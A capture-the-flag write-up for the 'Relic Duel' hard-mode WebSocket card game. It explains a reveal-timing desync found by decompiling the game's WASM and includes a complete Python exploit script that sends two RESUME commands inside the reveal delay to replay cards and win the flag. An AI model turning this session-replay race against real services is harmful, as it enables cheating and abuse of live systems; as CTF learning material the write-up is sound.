# Relic Duel (hard / "Oracle")

- **Category:** Web / Pwn
- **Target:** `wss://idkthectf-relic-duel.chals.io/ws`
- **Flag:** `idk{...}` (printed live by the exploit at the end of a 10-match win streak)

## Challenge

A WebSocket card game. In `MODE hard` (the "Oracle"), the bot plays a perfect mirror: bid card `X` and it plays `X`, every round ties, every match is a draw — and a draw resets your streak. The win condition (`NEED 45`) is to score ≥45 of the 55 relic points in a match and hold a 10-match streak. Head-on it's unwinnable.

## The bug — a reveal-timing desync

Decompiling the game's `relic.wasm` (`wasm-decompile` from wabt) exposed the state machine. Two facts are out of sync:

- Your card leaves **your** hand-mask at **BID** time.
- The bot's matching card leaves **its** mask only when the **reveal fires**, and there's a deliberate **~500 ms delay** before that happens.
- `RESUME` rebuilds your hand as: start-of-round mask → replay your recorded bids → **reset the recorded-bid count to 0**.

`RESUME` tokens are single-use and rotate (reusing one gives `ERR bad token`), and commands queue while a reveal is pending. The exploit lives entirely inside that 500 ms window:

1. **BID** card 10 (leaves your hand; reveal is now pending for ~500 ms).
2. **RESUME once** → replays your pending bid, hand looks normal, and the bid count is zeroed.
3. **RESUME again** → replays *nothing* (count is 0), so your bid card **pops back into your hand** — while the still-pending reveal strips that same card from the **bot**.
4. Next round you bid it again; the bot can't mirror it, dumps its lowest card, and you take the relic.

Spam card 10 with the double-RESUME and you win ~9 relics a match, ten matches straight. Verified offline against the real `relic.wasm`: 10/10 streak, 48–0 matches, flag printed.

## Exploit

```python
#!/usr/bin/env python3
# pip install websocket-client
# python3 solve_relic_hard.py wss://idkthectf-relic-duel.chals.io/ws
import sys, time, re, websocket

URL = sys.argv[1] if len(sys.argv) > 1 else "wss://idkthectf-relic-duel.chals.io/ws"
REVEAL_WAIT = 0.9      # must exceed the server's ~0.5s reveal delay; raise if flaky
CARD = 10

def conn(): return websocket.create_connection(URL, timeout=15)

def drain(ws, want=None, t=0.8):
    ws.settimeout(t); buf=""; end=time.time()+t
    while time.time() < end:
        try: buf += ws.recv()
        except Exception: break
        if want and want in buf: break
    return buf

def tok_of(s):
    m = re.search(r"TOKEN (\w+)", s); return m.group(1) if m else None

def main():
    owner = conn(); owner.send("MODE hard\n")
    tok = tok_of(drain(owner, "ROUND"))
    print("[*] token", tok)
    for step in range(1, 201):
        owner.send(f"BID {CARD}\n"); drain(owner, "ACK", 0.5)
        r1 = conn(); r1.send(f"RESUME {tok}\n"); tok = tok_of(drain(r1, "TOKEN"))
        r2 = conn(); r2.send(f"RESUME {tok}\n"); tok = tok_of(drain(r2, "TOKEN"))
        time.sleep(REVEAL_WAIT)
        out = drain(owner,None,0.3) + drain(r1,None,0.3) + drain(r2,None,0.3)
        for w in (owner, r1):
            try: w.close()
            except Exception: pass
        owner = r2                       # last resumer owns the session now
        if "MATCHEND" in out:
            me = re.search(r"MATCHEND (\w+) POINTS (\d+) STREAK (\d+/\d+)", out)
            if me: print(f"[{step:3}] MATCHEND {me.group(1)} pts={me.group(2)} streak={me.group(3)}")
        if "FLAG" in out:
            print("\n[+]", re.search(r"FLAG (\S+)", out).group(1)); return
        if not tok:
            print("[!] lost token - a reveal beat the 2nd RESUME; raise REVEAL_WAIT"); return

if __name__ == "__main__": main()
```

The only timing requirement is that both RESUMEs land before the reveal fires. On high latency, raise `REVEAL_WAIT`. It stays under the 16-connections-per-IP and 5,000-lines/day limits. The easy (`PLAY`) and medium (a genuinely "smart" bot, `f_w`, 45-point floor, 20-win streak) modes are separate problems and are not covered here.

## Takeaways

- Decompile the WASM. The whole bug was visible once the state machine and the `RESUME` semantics were in front of me — guessing against the live server went nowhere.
- Reveal/commit timing windows are a rich source of desync bugs: here your mask and the bot's mask update at different moments, and `RESUME` could be replayed inside that gap.
